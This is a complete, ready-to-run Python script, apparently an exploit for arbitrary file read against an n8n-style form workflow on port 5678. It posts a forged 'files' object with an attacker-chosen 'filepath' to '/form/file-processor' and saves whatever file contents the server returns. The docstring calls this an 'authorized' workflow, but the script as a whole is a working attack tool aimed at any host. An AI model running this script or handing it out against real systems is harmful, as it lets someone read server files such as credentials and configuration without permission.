"""Read a file through the authorized Nightmare form workflow."""

import argparse
import sys
import requests


parser = argparse.ArgumentParser()
parser.add_argument("host")
parser.add_argument("path")
parser.add_argument("--output")
args = parser.parse_args()

endpoint = f"http://{args.host}:5678/form/file-processor"
body = {
    "files": {
        "field-0": {
            "filepath": args.path,
            "originalFilename": "document.txt",
            "mimetype": "text/plain",
            "size": 1,
        }
    }
}
response = requests.post(endpoint, json=body, timeout=15)
print(f"HTTP {response.status_code}; {len(response.content)} bytes", file=sys.stderr)
if args.output:
    with open(args.output, "wb") as handle:
        handle.write(response.content)
else:
    sys.stdout.buffer.write(response.content)
